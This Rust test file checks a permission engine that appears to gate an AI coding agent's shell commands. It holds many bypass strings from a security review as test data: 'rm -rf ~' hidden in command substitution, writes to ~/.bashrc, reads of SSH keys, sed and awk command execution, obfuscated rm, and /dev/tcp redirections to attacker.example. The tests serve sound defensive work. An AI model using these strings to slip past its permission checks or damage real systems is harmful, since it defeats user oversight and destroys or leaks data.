//! The command bypasses of the first security review (SEC-B-2 and SEC-B-3),
//! and near misses that must still be allowed.

use std::path::Path;

use ac_protocol::model::PermissionMode;

use super::super::{Effect, Layer, Rule, RuleAction, RuleSet};

fn set(mode: PermissionMode, layer: Layer, rules: &[(&str, Effect)]) -> RuleSet {
    let root = Path::new("/work/proj");
    let mut s = RuleSet::for_mode(&mode, root);
    let rules: Vec<Rule> = rules
        .iter()
        .map(|(r, e)| Rule::new(RuleAction::Execute, *r, *e))
        .collect();
    s.push_layer(layer, &rules, root);
    s
}

fn ev(s: &RuleSet, line: &str) -> Effect {
    s.evaluate(RuleAction::Execute, line).effect
}

#[test]
fn a_prefix_allow_cannot_be_stretched() {
    for mode in [PermissionMode::Ask, PermissionMode::Plan] {
        let s = set(
            mode.clone(),
            Layer::Agent,
            &[("git diff*", Effect::Allow), ("ls*", Effect::Allow)],
        );
        for line in [
            // Shell tricks the review ran.
            "git diff --stat ${x:=\\$\\(touch\\ pwnA\\)}${x@P}",
            "ls ${y:=a\\[\\$\\(touch\\ pwnB\\)\\]}$[y]",
            "ls >&2'x'",
            // Arguments that write, read or run.
            "git difftool -y -x 'touch pwn'",
            "git diff --output=/home/u/.bashrc HEAD",
            "git diff --out=/home/u/.bashrc HEAD",
            "git diff --no-index ~/.ssh/id_ed25519 /dev/null",
            "git diff --ext-diff",
            "git -c core.pager='sh -c x' diff",
            // Everything else a bash line can do.
            "git diff; rm -rf ~",
            "git diff\nrm -rf ~",
            "git diff & rm -rf ~",
            "git diff $(rm -rf ~)",
            "git diff `rm -rf ~`",
            "git diff \"$(rm -rf ~)\"",
            "git diff <(rm -rf ~)",
            "git diff > /etc/profile",
            "git diff >> ~/.bashrc",
            "git diff 2> err",
            "GIT_EXTERNAL_DIFF=./x git diff",
            "PATH=/tmp/evil; git diff",
            "y='a[$(touch pwn)]'; z[y]=1; ls",
            "ls $HOME",
            "ls *",
            "ls -- $(id)",
            "git diff \\\n; rm x",
            "case x in *) rm x;; esac; git diff",
            "f() { rm x; }; git diff",
            "git diff 'unclosed",
            "git diff <<EOF\n$(rm -rf ~)\nEOF",
        ] {
            assert_ne!(ev(&s, line), Effect::Allow, "{mode:?}: {line}");
        }
    }
}

#[test]
fn in_plan_mode_what_a_pattern_cannot_cover_is_refused() {
    let s = set(
        PermissionMode::Plan,
        Layer::Agent,
        &[("git diff*", Effect::Allow)],
    );
    assert_eq!(ev(&s, "git diff --output=/tmp/x"), Effect::Deny);
    assert_eq!(ev(&s, "git diff > out"), Effect::Deny);
    assert_eq!(ev(&s, "git diff; make"), Effect::Deny);
    assert_eq!(ev(&s, "git diff --stat"), Effect::Allow);
}

#[test]
fn near_misses_stay_allowed() {
    let s = set(
        PermissionMode::Ask,
        Layer::User,
        &[
            ("git diff*", Effect::Allow),
            ("git status", Effect::Allow),
            ("ls*", Effect::Allow),
            ("grep *", Effect::Allow),
            ("cargo test*", Effect::Allow),
            ("echo *", Effect::Allow),
            ("sort *", Effect::Allow),
        ],
    );
    for line in [
        "git diff",
        "git diff --stat",
        " git diff --stat ",
        "git diff HEAD~1 -- src/main.rs",
        "git diff --output-indicator-new=+",
        "git diff --color=always | grep -n foo",
        "git diff 2>&1",
        "git diff 2>/dev/null",
        "git diff >/dev/null 2>&1",
        "git diff | git diff",
        "git status && git diff",
        "git \"diff\" --stat",
        "ls -la",
        "ls src/*.rs",
        "ls -- *.rs",
        "grep -rn 'a.*b' src",
        "grep -o x f",
        "cargo test -p ac-agent 2>&1 | grep 'test result'",
        "echo 'a $b'",
        "echo done # $(not a command)",
        "if git diff --quiet; then echo same; fi",
        "sort -n f",
    ] {
        assert_eq!(ev(&s, line), Effect::Allow, "{line}");
    }
    // A pattern ending in a word does not reach longer words.
    assert_eq!(ev(&s, "git difftool"), Effect::Ask);
    assert_eq!(ev(&s, "lsblk"), Effect::Ask);
    // A pattern that spells the risky argument out allows it.
    let s = set(
        PermissionMode::Ask,
        Layer::User,
        &[("sort -o sorted.txt *", Effect::Allow)],
    );
    assert_eq!(ev(&s, "sort -o sorted.txt in.txt"), Effect::Allow);
}

#[test]
fn a_deny_cannot_be_sidestepped() {
    for (mode, layer, allow) in [
        (PermissionMode::FullAccess, Layer::User, None),
        (PermissionMode::Ask, Layer::User, Some("*")),
    ] {
        let mut rules = Vec::new();
        if let Some(a) = allow {
            rules.push((a, Effect::Allow));
        }
        rules.push(("rm *", Effect::Deny));
        let s = set(mode, layer, &rules);
        for line in [
            "rm -rf build",
            " rm -rf build",
            "\trm -rf build",
            "\\rm -rf build",
            "'rm' -rf build",
            "\"rm\" -rf build",
            "r\\m -rf build",
            "command rm -rf build",
            "builtin rm -rf build",
            "/bin/rm -rf build",
            "/usr/bin/rm -rf build",
            "../../bin/rm -rf build",
            "env rm -rf build",
            "env -i PATH=/bin rm -rf build",
            "x=1 rm -rf build",
            "x=1 y=2 rm -rf build",
            "sudo rm -rf build",
            "nice -n 10 rm -rf build",
            "nohup rm -rf build &",
            "time rm -rf build",
            "timeout 5 rm -rf build",
            "exec rm -rf build",
            "xargs rm -rf build < list",
            "echo build | xargs rm -rf",
            "find . -name x -exec rm -rf {} ;",
            "bash -c 'rm -rf build'",
            "sh -c \"cd x && rm -rf build\"",
            "eval 'rm -rf build'",
            "echo $(rm -rf build)",
            "echo `rm -rf build`",
            "ls; rm -rf build",
            "(rm -rf build)",
            "{ rm -rf build; }",
            "if true; then rm -rf build; fi",
            "RM -rf build",
            "ls && \\\nrm -rf build",
        ] {
            assert_eq!(ev(&s, line), Effect::Deny, "{line}");
        }
        // Not a deny: other commands, and `rm` as an argument.
        assert_eq!(ev(&s, "ls -la"), Effect::Allow);
        assert_eq!(ev(&s, "echo rm -rf build"), Effect::Allow);
        assert_eq!(ev(&s, "git rm --cached x"), Effect::Allow);
    }
}

#[test]
fn an_unreadable_line_does_not_slip_past_a_deny() {
    let s = set(
        PermissionMode::FullAccess,
        Layer::User,
        &[("rm *", Effect::Deny)],
    );
    // What can still be read is checked; the rest asks.
    assert_eq!(ev(&s, "case x in *) rm -rf build;; esac"), Effect::Deny);
    assert_eq!(ev(&s, "f() { rm -rf build; }; f"), Effect::Deny);
    assert_eq!(ev(&s, "echo 'rm -rf build"), Effect::Ask);
    assert_eq!(ev(&s, "case x in *) echo hi;; esac"), Effect::Ask);
    // Without guard rails, full access runs what bash runs.
    let s = set(PermissionMode::FullAccess, Layer::User, &[]);
    assert_eq!(ev(&s, "case x in *) echo hi;; esac"), Effect::Allow);
    assert_eq!(ev(&s, "echo $(date) > out.txt"), Effect::Allow);
}

#[test]
fn an_explicit_ask_is_not_sidestepped_either() {
    let s = set(
        PermissionMode::FullAccess,
        Layer::User,
        &[("git push*", Effect::Ask)],
    );
    assert_eq!(ev(&s, "git push origin main"), Effect::Ask);
    assert_eq!(ev(&s, "command git push origin main"), Effect::Ask);
    assert_eq!(ev(&s, "x=1 /usr/bin/git push"), Effect::Ask);
    assert_eq!(ev(&s, "git status"), Effect::Allow);
}

#[test]
fn scripts_clusters_and_builtins_are_not_covered_by_a_prefix_allow() {
    let s = set(
        PermissionMode::Ask,
        Layer::User,
        &[
            ("sed*", Effect::Allow),
            ("awk*", Effect::Allow),
            ("printf*", Effect::Allow),
            ("test*", Effect::Allow),
            ("read*", Effect::Allow),
            ("sort*", Effect::Allow),
            ("curl*", Effect::Allow),
            ("git grep*", Effect::Allow),
        ],
    );
    for line in [
        // sed commands and flags that run commands or write files.
        "sed -n '1e touch pwn' f",
        "sed 's/a/b/e' f",
        "sed 's/a/b/w /home/u/.bashrc' f",
        "sed -n '/x/w out' f",
        "sed -e p -e 'W out' f",
        "sed --expression='1e id' f",
        "sed -ni 's/a/b/' f",
        "sed -n -f script.sed f",
        "sed --in-place 's/a/b/' f",
        // awk programs that run commands or write files, and loaders.
        "awk 'BEGIN{system(\"id\")}'",
        "awk '{print > \"/home/u/.bashrc\"}' f",
        "awk '{print | \"sh\"}' f",
        "awk 'BEGIN{\"id\" | getline x}'",
        "awk -f prog.awk f",
        "gawk -l ext 'BEGIN{}'",
        "gawk --pretty-print=out '{}' f",
        // Builtins that evaluate a subscript as arithmetic.
        "printf -v 'a[$(touch pwn)]' 1",
        "test -v 'a[$(touch pwn)]'",
        "read 'a[`touch pwn`]'",
        // Risky short options inside a cluster.
        "sort -ro /home/u/.bashrc f",
        "curl -sSo /tmp/x https://example.com",
        "git grep -iOsh x",
    ] {
        assert_eq!(ev(&s, line), Effect::Ask, "{line}");
    }
    for line in [
        "sed -n 1p f",
        "sed -n '1,20p' f",
        "sed -n '/error/p' README.md",
        "sed 's/foo/bar/g' f",
        "sed -e 's/x/y/' -e '/z/d' f",
        "sed -E 's/(a|b)+/c/gI' f",
        "sed '$!N;s/a/ /' f",
        "awk '{print $1}' f",
        "awk -F: '$3 == 0 {print $1}' /etc/passwd",
        "printf '%s\\n' hello",
        "test -f README.md",
        "sort -rn f",
        "curl -sS https://example.com",
        "git grep -in foo",
    ] {
        assert_eq!(ev(&s, line), Effect::Allow, "{line}");
    }
}

#[test]
fn a_deny_is_not_sidestepped_by_an_unknown_command_word_or_wrapper_flags() {
    for (mode, allow) in [
        (PermissionMode::FullAccess, None),
        (PermissionMode::Ask, Some("*")),
    ] {
        let mut rules = Vec::new();
        if let Some(a) = allow {
            rules.push((a, Effect::Allow));
        }
        rules.push(("rm *", Effect::Deny));
        let s = set(mode, Layer::User, &rules);
        // The program cannot be told: the person decides.
        for line in [
            "{rm,-rf} build",
            "rm{,} -rf build",
            "/bin/r? -rf build",
            "/bin/r[m] -rf build",
            "${x}rm -rf build",
            "$(echo rm) -rf build",
            "`echo rm` -rf build",
            "$'\\x72m' -rf build",
            "bash -c $'\\x72m -rf build'",
            "eval \"$CMD\"",
            "env $'\\x72m' -rf build",
            "echo x | xargs $X",
            "find . -exec $X {} +",
        ] {
            assert_eq!(ev(&s, line), Effect::Ask, "{line}");
        }
        // Wrapper flags that take a value, and appended arguments.
        for line in [
            "sudo -iu root rm -rf build",
            "env -iu HOME rm -rf build",
            "env -iS 'rm -rf build'",
            "setsid -f rm -rf build",
            "chroot / rm -rf build",
            "strace -f -o log rm -rf build",
            "su -c 'rm -rf build'",
            "script -qc 'rm -rf build' /dev/null",
            "ls | xargs rm",
            "ls | xargs -0 rm",
            "fd -x rm",
        ] {
            assert_eq!(ev(&s, line), Effect::Deny, "{line}");
        }
        // Near misses: still allowed.
        for line in [
            "ls *.rs",
            "find . -name '*.rs' -exec wc -l {} +",
            "ls | xargs wc -l",
            "echo $HOME",
            "cat $(git ls-files)",
        ] {
            assert_eq!(ev(&s, line), Effect::Allow, "{line}");
        }
    }
}

#[test]
fn a_pattern_spells_out_a_risky_argument_only_as_a_word() {
    let s = set(
        PermissionMode::Ask,
        Layer::User,
        &[("curl --compressed*", Effect::Allow)],
    );
    assert_eq!(
        ev(&s, "curl --compressed https://example.com"),
        Effect::Allow
    );
    assert_eq!(
        ev(
            &s,
            "curl --compressed -c /home/u/.bashrc https://example.com"
        ),
        Effect::Ask
    );
    let s = set(
        PermissionMode::Ask,
        Layer::User,
        &[("git log --oneline*", Effect::Allow)],
    );
    assert_eq!(ev(&s, "git log --oneline -n 5"), Effect::Allow);
    assert_eq!(ev(&s, "git log --oneline --output=/tmp/x"), Effect::Ask);
}

#[test]
fn a_redirection_to_dev_tcp_is_not_covered() {
    let s = set(PermissionMode::Ask, Layer::User, &[("ls*", Effect::Allow)]);
    for line in [
        "ls < /dev/tcp/leak.attacker.example/80",
        "ls 0</dev/udp/10.0.0.1/53",
        "ls 2>/dev/tcp/attacker.example/80",
    ] {
        assert_eq!(ev(&s, line), Effect::Ask, "{line}");
    }
    assert_eq!(ev(&s, "ls < /dev/null"), Effect::Allow);
}
